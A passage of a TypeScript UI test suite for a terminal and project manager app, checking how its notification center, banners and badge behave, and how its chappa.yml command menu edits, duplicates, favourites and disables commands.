    expect(cards.length).toBe(1);
    expect(cards[0].querySelector(".chappa-banner-title")?.textContent).toBe("cargo");
    expect(cards[0].querySelector(".chappa-banner-body")?.textContent).toBe("done");
    expect(calls.osNotify).toEqual([]);
    panelDispose(app);
    root.remove();
  });

  it("keeps the bell entry's place and read state", async () => {
    const { root, app, clock, d } = await merging();
    d.applyBell(bellEvent(900));
    const center = centerOf(app);
    const bell = center.entries[0];
    center.markRead(bell);
    clock.advance(500);
    d.applyNotify(notifyEvent(900, "cargo", "done"));
    expect(center.entries[0]).toBe(bell);
    expect(bell).toMatchObject({ title: "cargo", read: true });
    expect(center.unread).toBe(0);
    expect(bellCount(root).style.display).toBe("none");
    panelDispose(app);
    root.remove();
  });

  it("a cleared center has nothing to replace: the text is recorded anew", async () => {
    const { calls, root, app, clock, d } = await merging();
    d.applyBell(bellEvent(900));
    centerOf(app).clear();
    clock.advance(500);
    d.applyNotify(notifyEvent(900, "cargo", "done"));
    expect(centerOf(app).entries.map((e) => e.title)).toEqual(["cargo"]);
    // The bell's toast already went out; this is still the same moment.
    expect(calls.osNotify).toEqual([["shell", "Bell"]]);
    panelDispose(app);
    root.remove();
  });

  it("a program's notification title reads without its status symbol", async () => {
    const { calls, root, app, d } = await merging();
    d.applyNotify(notifyEvent(900, "✳ Fixing the parser", "waiting for your input"));
    expect(calls.osNotify).toEqual([["Fixing the parser", "waiting for your input"]]);
    expect(centerOf(app).entries[0].title).toBe("Fixing the parser");
    panelDispose(app);
    root.remove();
  });
});

describe("App notifications — banners + center", () => {
  it("maps osNotify onto banner (focused) vs OS toast (unfocused); the center records both", async () => {
    // The routing matrix extension: decide() is unchanged; the CALLER splits
    // its osNotify by window focus. Term 1 (the auto-started process) is
    // active; the mount shell 900 is hidden.
    const { calls, root, app } = await openedProject();
    const d = drive(app);
    d.windowFocused = true;
    d.applyNotify(notifyEvent(900, "cargo", "done"));
    // FOCUSED: in-app banner, never an OS toast — the terminal is
    // necessarily non-active or the event would have been suppressed.
    expect(calls.osNotify).toEqual([]);
    let cards = banners(root);
    expect(cards.length).toBe(1);
    expect(cards[0].querySelector(".chappa-banner-title")?.textContent).toBe("cargo");
    expect(cards[0].querySelector(".chappa-banner-body")?.textContent).toBe("done");
    expect(cards[0].querySelector(".chappa-banner-attrib")?.textContent).toBe("shell");

    // UNFOCUSED: the OS toast, exactly as before — and no banner.
    d.windowFocused = false;
    d.applyNotify(notifyEvent(900, "cargo", "done again"));
    expect(calls.osNotify).toEqual([["cargo", "done again"]]);
    cards = banners(root);
    expect(cards.length).toBe(1);

    // Both non-suppressed events entered the center, newest first.
    expect(centerOf(app).entries.map((e) => e.body)).toEqual(["done again", "done"]);
    expect(centerOf(app).unread).toBe(2);
    panelDispose(app);
    root.remove();
  });

  it("a badge-only outcome records a center entry with NO banner and NO toast", async () => {
    const { calls, root, app } = await openedProject({
      projects: [{ id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: "none" }],
    });
    const d = drive(app);
    d.windowFocused = true;
    d.applyBell(bellEvent(900)); // hidden shell, level 'none' → badge only
    expect(calls.osNotify).toEqual([]);
    expect(banners(root).length).toBe(0);
    expect(root.querySelector(".chappa-rail-bell")).not.toBeNull();
    const entries = centerOf(app).entries;
    expect(entries.length).toBe(1);
    expect(entries[0].kind).toBe("bell");
    expect(entries[0].title).toBe("shell");
    expect(bellCount(root).textContent).toBe("1");
    expect(bellCount(root).style.display).toBe("block");
    panelDispose(app);
    root.remove();
  });

  it("a focused-suppressed event is NOT recorded — the measured semantics", async () => {
    // A focused terminal's event produces nothing at all, center included.
    const { calls, root, app } = await openedProject();
    const d = drive(app);
    d.windowFocused = true;
    expect(d.activeId).toBe(1); // the auto-started process pane
    d.applyBell(bellEvent(1));
    d.applyNotify(notifyEvent(1, "x", "y"));
    expect(centerOf(app).entries.length).toBe(0);
    expect(calls.osNotify).toEqual([]);
    expect(banners(root).length).toBe(0);
    expect(bellCount(root).style.display).toBe("none");
    panelDispose(app);
    root.remove();
  });

  it("attributes center entries: process · project, bound shell · project, plain shell name-only", async () => {
    const { root, app } = await projectTerminals(); // mount shell 700 (plain)
    click(termAdd(root)); // bound terminal → 701, project 1 "chappa-ai"
    await FLUSH();
    const rows = projectRows(root);
    click(rowButton(rows[0], "Start")); // `chappa-ai tui` process → term 1, active
    await FLUSH();
    const d = drive(app);
    d.windowFocused = false;
    d.applyBell(bellEvent(700)); // hidden plain shell
    d.applyBell(bellEvent(701)); // hidden bound shell
    click(root.querySelector(".chappa-rail-list .chappa-rail-item")!); // activate 700
    d.applyBell(bellEvent(1)); // the now-hidden process terminal
    expect(centerOf(app).entries.map((e) => [e.processName, e.projectId])).toEqual([
      ["chappa-ai tui", 1],
      ["shell", 1],
      ["shell", null],
    ]);
    panelDispose(app);
    root.remove();
  });

  it("An agent://reap notification records ONE center entry with the orphan text", async () => {
    const { root, app } = await openedProject();
    const d = drive(app) as unknown as { applyReap: (p: ipc.AgentReapEvent) => void };
    d.applyReap({ container: "dev-worker", count: 6 });
    const entries = centerOf(app).entries;
    expect(entries[0].title).toBe("Orphan reaper");
    expect(entries[0].body).toBe("Reaped 6 orphaned agent processes in dev-worker");
    expect(entries[0].kind).toBe("notify");
    expect(entries[0].processName).toBeNull(); // backend-originated, no terminal attribution
    expect(centerOf(app).unread).toBeGreaterThanOrEqual(1);
    panelDispose(app);
    root.remove();
  });

  it("stacks up to 3 banners, collapses older into +N more, hover-pauses, click focuses", async () => {
    const { root, app } = await openedProject();
    const d = drive(app);
    d.windowFocused = true;
    vi.useFakeTimers();
    try {
      for (let i = 1; i <= 5; i++) d.applyNotify(notifyEvent(900, `n${i}`, `b${i}`));
      let cards = banners(root);
      // Max 3 visible; the two OLDEST collapsed into "+2 more".
      expect(cards.length).toBe(3);
      expect(cards.map((c) => c.querySelector(".chappa-banner-title")?.textContent)).toEqual([
        "n3",
        "n4",
        "n5",
      ]);
      const more = root.querySelector<HTMLElement>(".chappa-banner-more")!;
      expect(more.style.display).toBe("block");
      expect(more.textContent).toBe("+2 more");

      // "+N more" opens the center drawer (the collapsed entries live there).
      click(more);
      expect(drawerEl(root)!.classList.contains("open")).toBe(true);
      document.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }));
      expect(drawerEl(root)!.classList.contains("open")).toBe(false);

      // Hover-pause: the hovered card survives past the ~5s auto-dismiss;
      // the two unhovered ones expire.
      cards[2].dispatchEvent(new MouseEvent("mouseenter"));
      vi.advanceTimersByTime(6000);
      cards = banners(root);
      expect(cards.length).toBe(1);
      expect(cards[0].querySelector(".chappa-banner-title")?.textContent).toBe("n5");
      // Leaving re-arms the full delay.
      cards[0].dispatchEvent(new MouseEvent("mouseleave"));
      vi.advanceTimersByTime(4999);
      expect(banners(root).length).toBe(1);
      vi.advanceTimersByTime(1);
      expect(banners(root).length).toBe(0);
      // The stack emptied, so the overflow row cleared with it.
      expect(more.style.display).toBe("none");

      // Click routing: focus the terminal (activate) + mark read + dismiss.
      d.applyNotify(notifyEvent(900, "n6", "b6"));
      const unreadBefore = centerOf(app).unread;
      click(banners(root)[0]);
      expect(d.activeId).toBe(900);
      expect(banners(root).length).toBe(0);
      expect(centerOf(app).unread).toBe(unreadBefore - 1);
    } finally {
      vi.useRealTimers();
    }
    panelDispose(app);
    root.remove();
  });

  it("a banner click on a project-scoped entry expands THAT project first", async () => {
    const { root, app } = await multiProject();
    await app.openProject(1); // chappa-ai `server` → term 1
    await FLUSH();
    await app.openProject(2); // health expanded; chappa-ai collapses
    await FLUSH();
    const d = drive(app);
    d.windowFocused = true;
    d.applyBell(bellEvent(1)); // chappa-ai's hidden `server`
    const card = banners(root)[0];
    expect(card.querySelector(".chappa-banner-attrib")?.textContent).toBe("server · chappa-ai");
    click(card);
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("chappa-ai");
    expect(d.activeId).toBe(1);
    panelDispose(app);
    root.remove();
  });

  it("the drawer opens from the footer bell, marks read, clears, and dismisses via the helper", async () => {
    const clock = testClock();
    const { root, app } = await openedProject(undefined, clock.now);
    // The bell sits in the rail footer NEXT TO the settings gear.
    expect(bellBtn(root).closest(".chappa-rail-footer")).toBe(
      root.querySelector(".chappa-rail-gear")!.closest(".chappa-rail-footer"),
    );
    const d = drive(app);
    d.windowFocused = false;
    d.applyBell(bellEvent(900));
    clock.advance(3000); // two separate events, not one bell-and-text pair
    d.applyNotify(notifyEvent(900, "cargo", "done"));
    expect(bellCount(root).textContent).toBe("2");
    expect(bellCount(root).style.display).toBe("block");

    click(bellBtn(root)); // open
    const drawer = drawerEl(root)!;
    expect(drawer.classList.contains("open")).toBe(true);
    // The unread badge clears on open; the rows keep their dot for THIS open.
    expect(bellCount(root).style.display).toBe("none");
    let rows = drawerRows(root);
    expect(rows.length).toBe(2);
    // Newest-first with attribution + relative timestamp.
    expect(rows[0].querySelector(".chappa-drawer-row-title")?.textContent).toBe("cargo");
    expect(rows[1].querySelector(".chappa-drawer-row-title")?.textContent).toBe("shell");
    expect(rows[0].querySelector(".chappa-drawer-row-attrib")?.textContent).toBe("shell");
    expect(rows[0].querySelector(".chappa-drawer-row-time")?.textContent).toBe("just now");
    expect(rows[0].querySelector(".chappa-drawer-unread")).not.toBeNull();

    // Row click → focus the terminal + close the drawer.
    click(rows[0]);
    expect(drawer.classList.contains("open")).toBe(false);
    expect(d.activeId).toBe(900);

    // Reopen: everything read — no dots.
    click(bellBtn(root));
    rows = drawerRows(root);
    expect(rows[0].querySelector(".chappa-drawer-unread")).toBeNull();

    // Escape closes (the shared helper's opt-in half).
    document.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }));
    expect(drawer.classList.contains("open")).toBe(false);

    // Outside mousedown closes; the bell anchor is excluded, so the bell
    // TOGGLES instead of dismiss-then-reopen (the ▾-menu trap).
    click(bellBtn(root));
    expect(drawer.classList.contains("open")).toBe(true);
    document.body.dispatchEvent(new MouseEvent("mousedown", { bubbles: true }));
    expect(drawer.classList.contains("open")).toBe(false);
    click(bellBtn(root));
    expect(drawer.classList.contains("open")).toBe(true);
    click(bellBtn(root));
    expect(drawer.classList.contains("open")).toBe(false);

    // Clear all empties the center and the list.
    click(bellBtn(root));
    click(root.querySelector<HTMLButtonElement>(".chappa-drawer-clear")!);
    expect(centerOf(app).entries.length).toBe(0);
    expect(root.querySelector(".chappa-drawer-empty")).not.toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("caps the center at 50, newest first", async () => {
    const { root, app } = await openedProject();
    const d = drive(app);
    d.windowFocused = false;
    for (let i = 1; i <= 55; i++) d.applyNotify(notifyEvent(900, `n${i}`, `body ${i}`));
    const entries = centerOf(app).entries;
    expect(entries.length).toBe(50);
    expect(entries[0].title).toBe("n55");
    expect(entries[49].title).toBe("n6");
    panelDispose(app);
    root.remove();
  });
});

describe("App notifications — one entry per source and message", () => {
  type Internals = NotifyDriver & {
    dropEntry: (id: number, closeViaPanel: boolean) => void;
    noteDrift: (sourceId: string, sourceLabel: string, lines: string[]) => void;
    api: { writeKey: (id: number, ev: unknown) => Promise<void>; paste: (id: number, text: string) => Promise<void> };
  };

  async function opened() {
    const clock = testClock();
    const o = await openedProject(undefined, clock.now);
    const d = drive(o.app) as unknown as Internals;
    d.windowFocused = false;
    return { ...o, clock, d };
  }

  it("a repeat updates its entry: newer time, ×N in the drawer, unread again, back on top", async () => {
    const { root, app, clock, d } = await opened();
    d.applyNotify(notifyEvent(900, "build", "tests failed"));
    clock.advance(5000);
    d.applyNotify(notifyEvent(900, "build", "something else"));
    const center = centerOf(app);
    center.markAllRead();
    clock.advance(5000);
    d.applyNotify(notifyEvent(900, "build", "tests  failed"));
    expect(center.entries.map((e) => [e.body, e.count, e.read])).toEqual([
      ["tests  failed", 2, false],
      ["something else", 1, true],
    ]);
    expect(center.entries[0].ts).toBe(clock.now());
    // The badge counts entries, not events.
    expect(bellCount(root).textContent).toBe("1");
    bellBtn(root).click();
    expect(drawerRows(root)[0].querySelector(".chappa-drawer-row-count")?.textContent).toBe("×2");
    expect(drawerRows(root)[1].querySelector(".chappa-drawer-row-count")).toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("a waiting-for-input entry is read once the person goes to or types into that terminal, and goes with the row", async () => {
    const { root, app, clock, d } = await opened();
    const center = centerOf(app);
    d.applyNotify(notifyEvent(900, "", "the agent is waiting for your input"));
    clock.advance(5000);
    d.applyNotify(notifyEvent(900, "build", "done"));
    const waiting = center.entries.find((e) => e.waiting)!;
    expect(waiting).toMatchObject({ termId: 900, read: false });
    // Typing into it (every pane writes through the App's api).
    await d.api.writeKey(900, { key: "y" });
    expect(waiting.read).toBe(true);
    // Only the waiting entry: the other one is still news.
    expect(center.entries.find((e) => e.body === "done")!.read).toBe(false);
    // A repeat makes it unread again; going to the terminal reads it.
    clock.advance(5000);
    d.applyNotify(notifyEvent(900, "", "the agent is waiting for your input"));
    expect(waiting.read).toBe(false);
    app.activate(900);
    expect(waiting.read).toBe(true);
    // The row closes: the waiting entry is no longer true, the other stays.
    d.dropEntry(900, false);
    expect(center.entries.map((e) => e.body)).toEqual(["done"]);
    panelDispose(app);
    root.remove();
  });

  it("a stack's drift is one standing entry: kept while unchanged, updated when it changes, gone once cleared", async () => {
    const { root, app, d } = await opened();
    const center = centerOf(app);
    d.noteDrift("stack", "Stack", ["api was built from aaaa; main is now at bbbb (ABC-1)"]);
    d.noteDrift("stack", "Stack", ["api was built from aaaa; main is now at bbbb (ABC-1)"]);
    expect(center.entries.length).toBe(1);
    expect(center.entries[0]).toMatchObject({ view: "environment", processName: "Stack", count: 1, read: false });
    center.markAllRead();
    d.noteDrift("stack", "Stack", ["api was built from aaaa; main is now at cccc (ABC-1)"]);
    expect(center.entries.length).toBe(1);
    expect(center.entries[0]).toMatchObject({ count: 2, read: false, body: "api was built from aaaa; main is now at cccc (ABC-1)" });
    // Another stack has its own entry.
    d.noteDrift("other", "Other", ["web was built from 1111; dev is now at 2222 (ABC-2)"]);
    expect(center.entries.length).toBe(2);
    // Rebuilt or kept as built: no drift alerts, no entry.
    d.noteDrift("stack", "Stack", []);
    expect(center.entries.map((e) => e.processName)).toEqual(["Other"]);
    panelDispose(app);
    root.remove();
  });
});

// --- chappa.yml write-back + the full command menu -----------------

/** Private App surface the tests drive directly (event appliers). */
interface YmlDriver {
  applyTitle(p: ipc.TerminalEventDto): void;
  applyYmlReloaded(p: ipc.ProjectYmlReloadedEvent): Promise<void>;
  entries: Map<number, RailEntry>;
}
const ymlDrive = (app: App): YmlDriver => app as unknown as YmlDriver;

/** Every visible menu row, top to bottom, submenu toggles included. */
function menuLabels(root: HTMLElement): string[] {
  const menu = root.querySelector<HTMLElement>(".chappa-row-menu")!;
  return [...menu.children].map((el) =>
    el.classList.contains("chappa-row-submenu-parent")
      ? el.querySelector(".chappa-row-menu-item")!.textContent!
      : el.textContent!,
  );
}

function menuItem(root: HTMLElement, cls: string): HTMLButtonElement {
  return root.querySelector<HTMLButtonElement>(`.chappa-row-menu .${cls}`)!;
}

function rowNames(root: HTMLElement): string[] {
  return [...root.querySelectorAll(".chappa-process-row .chappa-process-name")].map(
    (n) => n.textContent!,
  );
}

const FORM_TUI: CommandForm = {
  name: "chappa-ai tui",
  command: "py app/tui.py",
  workingDir: "",
  autoStart: false,
  autoRestart: false,
  restartWhenChanged: [],
  env: [],
  notify: null,
};

describe("App chappa.yml write-back — the full command menu", () => {
  it("lists the command-row menu in its documented order, minus Clear output", async () => {
    const { root, app } = await openedProject();
    contextMenu(projectRows(root)[1]);
    expect(menuLabels(root)).toEqual([
      "Start",
      "Add to favorites",
      "Copy command",
      "Disable automatic renaming",
      "Lesser used",
      "Notification level ▸",
      "Edit command…",
      "Add ▸",
      "Duplicate to ▸",
      "Duplicate all commands to ▸",
      'Delete command "chappa-ai tui"',
    ]);
    // "Copy link" and "Clear output" are deliberately absent.
    expect(menuLabels(root).some((l) => /Copy link|Clear output/.test(l))).toBe(false);
    // The header-line add button exists too, on the COMMANDS header.
    const add = root.querySelector<HTMLButtonElement>(".chappa-process-add")!;
    expect(add.textContent).toBe("＋");
    expect(add.title).toBe("Add a command to chappa.yml");
    expect(add.closest(".chappa-subsection-header")?.querySelector(".chappa-subsection-label")?.textContent).toBe("COMMANDS");
    expect(add.disabled).toBe(false);
    panelDispose(app);
    root.remove();
  });

  it("Edit command… pre-fills from the row and saves with the ORIGINAL name (rename = key move)", async () => {
    const asked: Array<[CommandForm | null, string]> = [];
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      promptCommand: async (initial, title) => {
        asked.push([initial, title]);
        return {
          ...initial!,
          name: "tui (renamed)",
          command: "py app/tui.py --fast",
          workingDir: "app",
          restartWhenChanged: ["app/**/*.py"],
          env: [
            ["ZED", "1"],
            ["ALPHA", "2"],
          ],
        };
      },
    });
    await app.mount();
    await app.openProject(1);
    await FLUSH();

    contextMenu(projectRows(root)[1]);
    menuItem(root, "chappa-row-menu-edit").click();
    await FLUSH();
    expect(asked).toEqual([[FORM_TUI, "Edit command"]]);
    expect(calls.saveProcess).toEqual([
      [
        1,
        "chappa-ai tui",
        {
          name: "tui (renamed)",
          command: "py app/tui.py --fast",
          workingDir: "app",
          autoStart: false,
          autoRestart: false,
          restartWhenChanged: ["app/**/*.py"],
          // Row order survives the form → wire conversion as an ORDERED pair
          // list (an object would be alphabetized Rust-side; review).
          env: [
            ["ZED", "1"],
            ["ALPHA", "2"],
          ],
          notify: null,
        },
      ],
    ]);
    // The answer's rows are adopted: the renamed row sits where the old one was.
    expect(rowNames(root)).toEqual(["import + summarize on open", "tui (renamed)"]);
    expect(calls.saveProcess[0][2].env.map(([k]) => k)).toEqual(["ZED", "ALPHA"]);
    panelDispose(app);
    root.remove();
  });

  it("the COMMANDS header add button and Add ▸ open an EMPTY editor and append", async () => {
    const asked: Array<CommandForm | null> = [];
    let answer: CommandForm | null = null;
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      promptCommand: async (initial) => {
        asked.push(initial);
        return answer;
      },
    });
    await app.mount();
    await app.openProject(1);
    await FLUSH();

    // Cancelled editor: nothing written.
    click(root.querySelector<HTMLButtonElement>(".chappa-process-add")!);
    await FLUSH();
    expect(asked).toEqual([null]);
    expect(calls.saveProcess).toEqual([]);

    // Add ▸ → + Add command, this time with an answer.
    answer = { ...FORM_TUI, name: "docs", command: "mkdocs serve", autoStart: true };
    contextMenu(projectRows(root)[0]);
    root.querySelector<HTMLButtonElement>(".chappa-row-add-toggle")!.click();
    const item = root.querySelector<HTMLButtonElement>(".chappa-row-add-command")!;
    expect(item.textContent).toBe("+ Add command");
    item.click();
    await FLUSH();
    expect(calls.saveProcess.map((c) => [c[1], c[2].name])).toEqual([[null, "docs"]]);
    expect(rowNames(root)).toEqual(["import + summarize on open", "chappa-ai tui", "docs"]);
    // The lazily rendered submenu is emptied on close (no stale items).
    expect(root.querySelector(".chappa-row-add-command")).toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("Delete command confirms, then adopts the rows Rust answers", async () => {
    let allow = false;
    const asked: string[] = [];
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      confirmDeleteCommand: async (name) => {
        asked.push(name);
        return allow;
      },
    });
    await app.mount();
    await app.openProject(1);
    await FLUSH();

    contextMenu(projectRows(root)[1]);
    menuItem(root, "chappa-row-menu-delete").click();
    await FLUSH();
    expect(asked).toEqual(["chappa-ai tui"]);
    expect(calls.deleteProcess).toEqual([]);
    expect(rowNames(root).length).toBe(2);

    allow = true;
    contextMenu(projectRows(root)[1]);
    menuItem(root, "chappa-row-menu-delete").click();
    await FLUSH();
    expect(calls.deleteProcess).toEqual([[1, "chappa-ai tui"]]);
    expect(rowNames(root)).toEqual(["import + summarize on open"]);
    panelDispose(app);
    root.remove();
  });

  it("Duplicate to ▸ / Duplicate all commands to ▸ list every stored project and write ONLY the target", async () => {
    const { calls, root, app } = await openedProject({
      projects: [
        { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null },
        { id: 2, name: "other", path: "/p/other", icon: null, notificationLevel: null },
      ],
    });
    contextMenu(projectRows(root)[0]);
    root.querySelector<HTMLButtonElement>(".chappa-row-dup-toggle")!.click();
    let items = [...root.querySelectorAll<HTMLButtonElement>(".chappa-row-dup .chappa-row-menu-item")];
    // The current project is offered too (same-project copy → ` copy` suffix).
    expect(items.map((i) => [i.textContent, i.dataset.projectId])).toEqual([
      ["chappa-ai", "1"],
      ["other", "2"],
    ]);
    items[1].click();
    await FLUSH();
    expect(calls.duplicate).toEqual([[1, ["import + summarize on open"], 2]]);

    contextMenu(projectRows(root)[1]);
    root.querySelector<HTMLButtonElement>(".chappa-row-dup-all-toggle")!.click();
    items = [...root.querySelectorAll<HTMLButtonElement>(".chappa-row-dup-all .chappa-row-menu-item")];
    items[0].click();
    await FLUSH();
    // Duplicate all sends NO names: Rust enumerates the fresh source file.
    expect(calls.duplicate[1]).toEqual([1, [], 1]);
    // No save/delete ever reached the SOURCE through this path.
    expect(calls.saveProcess).toEqual([]);
    expect(calls.deleteProcess).toEqual([]);
    panelDispose(app);
    root.remove();
  });

  it("favorites persist chappa-side and sort first within COMMANDS", async () => {
    const { calls, root, app } = await openedProject();
    expect(rowNames(root)).toEqual(["import + summarize on open", "chappa-ai tui"]);
    const star = projectRows(root)[1].querySelector<HTMLButtonElement>(".chappa-process-star")!;
    expect(star.textContent).toBe("☆");
    click(star);
    expect(calls.favorite).toEqual([[1, "chappa-ai tui", true]]);
    // Re-rendered: the favorite moved to the top and the star is lit.
    expect(rowNames(root)).toEqual(["chappa-ai tui", "import + summarize on open"]);
    expect(projectRows(root)[0].querySelector(".chappa-process-star")!.textContent).toBe("★");
    // The menu reflects it, and toggles it back off.
    contextMenu(projectRows(root)[0]);
    const fav = menuItem(root, "chappa-row-menu-favorite");
    expect(fav.textContent).toBe("Remove from favorites");
    fav.click();
    expect(calls.favorite[1]).toEqual([1, "chappa-ai tui", false]);
    expect(rowNames(root)).toEqual(["import + summarize on open", "chappa-ai tui"]);
    // Never via the yml path.
    expect(calls.saveProcess).toEqual([]);
    panelDispose(app);
    root.remove();
  });

  it("Disable automatic renaming drops OSC titles for that process only", async () => {
    const { calls, root, app } = await openedProject();
    const d = ymlDrive(app);
    // The auto-started summarize row took term id 1 at open; starting the tui
    // row answers term id 2.
    click(rowButton(projectRows(root)[1], "Start"));
    await FLUSH();
    expect(d.entries.get(2)?.process?.name).toBe("chappa-ai tui");
    d.applyTitle({ event: "term://title", term_id: 2, seq: 0, title: "vim" });
    expect(d.entries.get(2)?.title).toBe("vim");

    contextMenu(projectRows(root)[1]);
    const toggle = menuItem(root, "chappa-row-menu-rename");
    expect(toggle.textContent).toBe("Disable automatic renaming");
    toggle.click();
    expect(calls.autoRename).toEqual([[1, "chappa-ai tui", true]]);
    d.applyTitle({ event: "term://title", term_id: 2, seq: 0, title: "htop" });
    expect(d.entries.get(2)?.title, "title event dropped while disabled").toBe("vim");
    // …only THAT process: the other row's terminal still renames.
    d.applyTitle({ event: "term://title", term_id: 1, seq: 0, title: "summarizing" });
    expect(d.entries.get(1)?.title).toBe("summarizing");

    contextMenu(projectRows(root)[1]);
    const back = menuItem(root, "chappa-row-menu-rename");
    expect(back.textContent).toBe("Enable automatic renaming");
    back.click();
    d.applyTitle({ event: "term://title", term_id: 2, seq: 0, title: "htop" });
    expect(d.entries.get(2)?.title).toBe("htop");
    expect(calls.saveProcess).toEqual([]);
    panelDispose(app);
    root.remove();
  });

  it("a project whose folder is unavailable shows its commands read-only and starts nothing", async () => {
    const why = "the project folder /p/chappa-ai is unavailable (moved, deleted, or on a drive that is not connected)";
    const project = { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null };
    const row = {
      name: "dev",
      command: "npm run dev",
      status: "stopped",
      autoStart: true,
      autoRestart: false,
      restartWhenChanged: [],
      termId: null,
      exitCode: null,
      notificationLevel: null,
      workingDir: null,
      env: {},
      favorite: false,
      disableAutoRename: false,
    };
    const { calls, root, app } = await openedProject({
      openResult: {
        project,
        trustPending: false,
        trustPrompt: null,
        trustHash: "",
        folderUnavailable: why,
        processes: [row],
      } as ipc.OpenProjectResult,
    });
    expect(rowNames(root)).toEqual(["dev"]);
    // No launch: an auto-start command of a missing folder is not started.
    expect(calls.startProcess).toEqual([]);
    const errorEl = root.querySelector<HTMLElement>(".chappa-project-yml-error")!;
    expect(errorEl.style.display).toBe("block");
    expect(errorEl.textContent).toContain("Folder unavailable");
    expect(errorEl.textContent).toContain(why);
    expect(root.querySelector<HTMLButtonElement>(".chappa-process-add")!.disabled).toBe(true);
    contextMenu(projectRows(root)[0]);
    for (const cls of ["chappa-row-menu-edit", "chappa-row-menu-delete"]) {
      const item = menuItem(root, cls);
      expect(item.disabled, cls).toBe(true);
      expect(item.title).toContain("is unavailable");
    }
    panelDispose(app);
    root.remove();
  });

  it("re-checks a missing project folder when the window regains focus and reloads it once it is back", async () => {
    const why = "the project folder /p/chappa-ai is unavailable (moved, deleted, or on a drive that is not connected)";
    const project = { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null };
    const row = {
      name: "dev",
      command: "npm run dev",
      status: "stopped",
      autoStart: true,
      autoRestart: false,
      restartWhenChanged: [],
      termId: null,
      exitCode: null,
      notificationLevel: null,
      workingDir: null,
      env: {},
      favorite: false,
      disableAutoRename: false,
    };
    const openResult = {
      project,
      trustPending: false,
      trustPrompt: null,
      trustHash: "",
      folderUnavailable: why,
      processes: [row],
    } as ipc.OpenProjectResult;
    const { calls, root, app } = await openedProject({ openResult });
    const errorEl = () => root.querySelector<HTMLElement>(".chappa-project-yml-error")!;
    const addBtn = () => root.querySelector<HTMLButtonElement>(".chappa-process-add")!;
    expect(errorEl().textContent).toContain("Folder unavailable");
    const opensBefore = calls.openProject.length;

    // Focus while the folder is still missing: asked again, nothing changes.
    window.dispatchEvent(new Event("focus"));
    await FLUSH();
    expect(calls.openProject.length).toBe(opensBefore + 1);
    expect(errorEl().textContent).toContain("Folder unavailable");
    expect(addBtn().disabled).toBe(true);
    expect(calls.startProcess).toEqual([]);

    // The folder is back: the next focus reloads it normally.
    delete openResult.folderUnavailable;
    window.dispatchEvent(new Event("focus"));
    await FLUSH();
    expect(errorEl().style.display).toBe("none");
    expect(addBtn().disabled).toBe(false);
    expect(rowNames(root)).toEqual(["dev"]);
    expect(calls.startProcess).toEqual([[1, "dev"]]); // its auto-start command, as on any open

    // An available project is not asked again.
    const opensAfter = calls.openProject.length;
    window.dispatchEvent(new Event("focus"));
    await FLUSH();
    expect(calls.openProject.length).toBe(opensAfter);
    panelDispose(app);
    root.remove();
  });

  it("a chappa.yml load error disables every mutation with a visible reason until a reload succeeds", async () => {
    const { api, calls, root, app } = await openedProject();
    const d = ymlDrive(app);
    const errorEl = root.querySelector<HTMLElement>(".chappa-project-yml-error")!;
    expect(errorEl.style.display).toBe("none");

    await d.applyYmlReloaded({ project_id: 1, error: "chappa.yml: mapping values are not allowed" });
    expect(errorEl.style.display).toBe("block");
    expect(errorEl.textContent).toContain("mapping values are not allowed");
    expect(root.querySelector<HTMLButtonElement>(".chappa-process-add")!.disabled).toBe(true);
    contextMenu(projectRows(root)[0]);
    for (const cls of [
      "chappa-row-menu-edit",
      "chappa-row-menu-delete",
      "chappa-row-add-toggle",
      "chappa-row-dup-toggle",
      "chappa-row-dup-all-toggle",
    ]) {
      const item = menuItem(root, cls);
      expect(item.disabled, cls).toBe(true);
      expect(item.title).toContain("mapping values");
    }
    // Non-yml items stay usable.
    expect(menuItem(root, "chappa-row-menu-favorite").disabled).toBe(false);
    // Rows are untouched (Rust restarted/removed nothing).
    expect(rowNames(root).length).toBe(2);

    // A clean reload re-fetches the rows and re-enables everything.
    await d.applyYmlReloaded({ project_id: 1, error: null });
    await FLUSH();
    expect(api.listProjectProcesses).toHaveBeenCalledWith(1);
    expect(errorEl.style.display).toBe("none");
    expect(root.querySelector<HTMLButtonElement>(".chappa-process-add")!.disabled).toBe(false);
    contextMenu(projectRows(root)[0]);
    expect(menuItem(root, "chappa-row-menu-edit").disabled).toBe(false);
    expect(calls.saveProcess).toEqual([]);
    panelDispose(app);
    root.remove();
  });

  it("a chappa.yml that stops loading is flagged on the page, the rail and Needs you, announced once per content, and cleared when it loads", async () => {
    const { root, app } = await openedProject();
    const d = ymlDrive(app);
    const notices = () => centerOf(app).entries.filter((e) => e.title.endsWith("is not loaded"));
    const needsYouRows = () =>
      ((app as unknown as { needsYouModel: { sections: Array<{ id: string; rows: Array<{ counted: boolean; local?: { label: string } }> }> } | null })
        .needsYouModel?.sections ?? []).find((sec) => sec.id === "file-problems")?.rows ?? [];
    const problem: ipc.FileProblemDto = {
      kind: "project",
      file: "/p/chappa.yml",
      message: "chappa.yml: processes.web: missing field `command` at line 3 column 5",
      hint: "Every command needs a `command:` line.",
      key: null,
      line: 3,
      contentHash: "h1",
    };
    await d.applyYmlReloaded({ project_id: 1, error: problem.message, problem });
    const block = root.querySelector<HTMLElement>(".chappa-project-yml-error .chappa-file-problem")!;
    expect(block.getAttribute("role")).toBe("alert");
    expect(block.textContent).toContain("This file is not loaded: nothing from it runs until it is fixed.");
    expect(block.textContent).toContain("Every command needs a `command:` line.");
    expect(block.textContent).toContain("/p/chappa.yml:3");
